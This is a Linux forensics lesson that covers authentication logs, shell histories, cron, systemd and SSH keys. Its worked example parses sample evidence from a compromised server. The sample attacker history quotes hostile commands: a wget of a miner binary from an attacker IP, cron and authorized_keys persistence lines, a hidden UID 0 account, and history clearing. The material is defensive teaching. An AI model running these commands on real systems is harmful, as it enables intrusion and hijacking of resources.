---
title: Linux artefacts
module: 3
position: 2
minutes: 40
objectives:
  - Analyse authentication and system logs
  - Find persistence and user activity
  - Investigate a compromised server
skills: [forensic-artefact-analysis]
sources:
  - title: "SANS: Linux forensics and incident response cheat sheets"
    url: https://www.sans.org/posters/linux-forensics-incident-response-cheat-sheet/
  - title: "MITRE ATT&CK: Persistence tactic"
    url: https://attack.mitre.org/tactics/TA0003/
  - title: "systemd journalctl manual"
    url: https://www.freedesktop.org/software/systemd/man/latest/journalctl.html
---

## Why this matters

Most internet-facing servers run Linux, so many breach investigations end up on a Linux host: a web server with a planted web shell, a cloud VM mining cryptocurrency, a jump host used to move further into the network. Linux keeps fewer GUI-style artefacts than Windows but rich **logs**, **shell histories**, **configuration files** and file system timestamps that, read together, reconstruct how an attacker got in, what they did and how they stayed.

## Where to look

| Question | Artefacts |
|---|---|
| Who logged in? | `/var/log/auth.log` (Debian/Ubuntu) or `/var/log/secure` (RHEL), `journalctl -u ssh`, `wtmp`/`btmp`/`lastlog` (`last`, `lastb`) |
| What commands ran? | `~/.bash_history`, `~/.zsh_history` (unreliable: can be disabled or wiped), auditd logs (`ausearch`), sudo entries in auth logs |
| Persistence? | cron (`/etc/crontab`, `/etc/cron.*`, `/var/spool/cron`), systemd units (`/etc/systemd/system`), `~/.ssh/authorized_keys`, shell start-up files (`.bashrc`, `/etc/profile.d`), new users in `/etc/passwd`, SUID binaries, kernel modules |
| What changed? | Recently modified files (`find -newermt`), package database (`dpkg -V`, `rpm -Va`), `/tmp` and `/dev/shm` contents |
| Web and app activity | Web server access and error logs, application logs, container logs |

Collect logs before rotation deletes them, and remember an attacker with root can edit any of these: compare with logs forwarded to a central server.

## Investigating a compromised server

The example parses a server's `auth.log`, shell history, crontab and `authorized_keys` (as copied from an image of `/`) to reconstruct an intrusion:

```python
import re
from collections import Counter
auth_log = """Nov 29 01:52:11 web01 sshd[2201]: Failed password for invalid user oracle from 45.142.120.11 port 51220 ssh2
Nov 29 01:52:13 web01 sshd[2203]: Failed password for invalid user test from 45.142.120.11 port 51244 ssh2
Nov 29 01:52:16 web01 sshd[2205]: Failed password for deploy from 45.142.120.11 port 51262 ssh2
Nov 29 01:52:19 web01 sshd[2207]: Failed password for deploy from 45.142.120.11 port 51270 ssh2
Nov 29 01:53:02 web01 sshd[2210]: Accepted password for deploy from 45.142.120.11 port 51301 ssh2
Nov 29 01:54:40 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash
Nov 29 01:58:15 web01 useradd[2311]: new user: name=sysupdate, UID=0, GID=0, home=/root, shell=/bin/bash
Nov 29 08:15:44 web01 sshd[3120]: Accepted publickey for ana from 10.0.4.20 port 50110 ssh2"""
bash_history = """cd /tmp
wget http://45.142.120.11/x86_64 -O .kworker
chmod +x .kworker
./.kworker -o pool.example-mining.net:3333 &
echo '*/10 * * * * root /tmp/.kworker >/dev/null 2>&1' >> /etc/crontab
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOq... root@kali' >> /root/.ssh/authorized_keys
history -c"""
crontab = "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n*/10 * * * * root /tmp/.kworker >/dev/null 2>&1"
authorized_keys = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIB7... ana@laptop\nssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOq... root@kali"

fails = Counter(re.findall(r"Failed password for (?:invalid user )?\S+ from (\S+)", auth_log))
print("failed SSH logins by IP:", dict(fails))
for line in auth_log.splitlines():
    if re.search(r"Accepted .* from (\S+)", line) and re.search(r"from (\S+)", line).group(1) in fails:
        print("compromise:", line[:15], re.search(r"Accepted (\w+) for (\S+) from (\S+)", line).groups())
    if "sudo:" in line or "new user" in line: print("escalation/persistence:", line[:15], line.split(": ", 1)[1][:75])
print("\nattacker commands (history):")
for cmd in bash_history.splitlines():
    tag = ("download" if "wget" in cmd else "execute" if cmd.startswith("./") else "persistence" if ">> /" in cmd
           else "anti-forensics" if "history -c" in cmd else "")
    if tag: print(f"  [{tag:14}] {cmd[:70]}")
print("\nsuspicious cron entries:", [l for l in crontab.splitlines() if "/tmp/" in l])
print("unexpected SSH keys:", [k.split()[-1] for k in authorized_keys.splitlines() if not k.endswith("@laptop")])
print("UID 0 accounts other than root:", re.findall(r"name=(\w+), UID=0", auth_log))
```

```text
failed SSH logins by IP: {'45.142.120.11': 4}
compromise: Nov 29 01:53:02 ('password', 'deploy', '45.142.120.11')
escalation/persistence: Nov 29 01:54:40   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash
escalation/persistence: Nov 29 01:58:15 new user: name=sysupdate, UID=0, GID=0, home=/root, shell=/bin/bash

attacker commands (history):
  [download      ] wget http://45.142.120.11/x86_64 -O .kworker
  [execute       ] ./.kworker -o pool.example-mining.net:3333 &
  [persistence   ] echo '*/10 * * * * root /tmp/.kworker >/dev/null 2>&1' >> /etc/crontab
  [persistence   ] echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOq... root@kali' >> /root/.
  [anti-forensics] history -c

suspicious cron entries: ['*/10 * * * * root /tmp/.kworker >/dev/null 2>&1']
unexpected SSH keys: ['root@kali']
UID 0 accounts other than root: ['sysupdate']
```

The story: password guessing from `45.142.120.11`, success as `deploy` (a weak password), `sudo` to root, a second root account (`sysupdate`, UID 0), a cryptominer disguised as `.kworker` in `/tmp`, persistence through cron and an SSH key, and `history -c` to cover tracks. The `history -c` in the saved history is a reminder that history files are only partly reliable: here the file was written before clearing took effect, but an attacker could just as easily have unset `HISTFILE`. Corroborate with auditd, process accounting and network logs, and hash the `.kworker` binary for malware analysis.

## Live response on Linux

If the system is still running, capture memory (AVML, LiME) and volatile state before changes: `ps auxf`, `ss -tanp`, `lsof -nP`, `who`, `/proc/<pid>/exe` and `cmdline` (a deleted-but-running binary can be copied from `/proc/<pid>/exe`), loaded modules (`lsmod`). Use trusted static binaries from your own media, because the system's `ps` or `ls` may be replaced by a rootkit.

## Common mistakes

- **Trusting tools on the compromised host.**
- **Treating shell history as complete.**
- **Missing UID 0 accounts** other than root.
- **Waiting until logs rotate.**
- **Deleting the malware** before acquiring it as evidence.

## Try it

A cloud VM's CPU has been at 100% for a week. You have a disk snapshot. List the first five things you check and why.

Possible answer: (1) `/var/log/auth.log` and `journalctl` for unusual logins (source IPs, times, accounts); (2) cron directories and systemd units for new or modified entries pointing to unusual paths; (3) `/tmp`, `/dev/shm`, `/var/tmp` and hidden files for binaries (hash them, check strings for mining pools); (4) `/etc/passwd` and all `authorized_keys` for new accounts and keys; (5) recently modified files with `find / -newermt` around the start of the CPU spike, plus web server logs if a web app may have been the entry point. Then compare with cloud audit logs (lesson 5.2) for API-level access.

## Summary

- Linux evidence lives in authentication and system logs, shell histories, cron, systemd, SSH keys, account files and file timestamps.
- Reconstruct intrusions by combining these: entry, escalation, persistence, actions and cover-up.
- Use trusted tools for live response, collect before rotation, and corroborate unreliable sources.

## Key terms

- **auth.log / secure:** Linux authentication logs.
- **Persistence:** Mechanisms that keep attacker access after reboots.
- **authorized_keys:** File listing public keys allowed to log in via SSH.
- **auditd:** Linux auditing subsystem recording system calls and commands.
- **Rootkit:** Malware that hides itself by subverting system tools or the kernel.
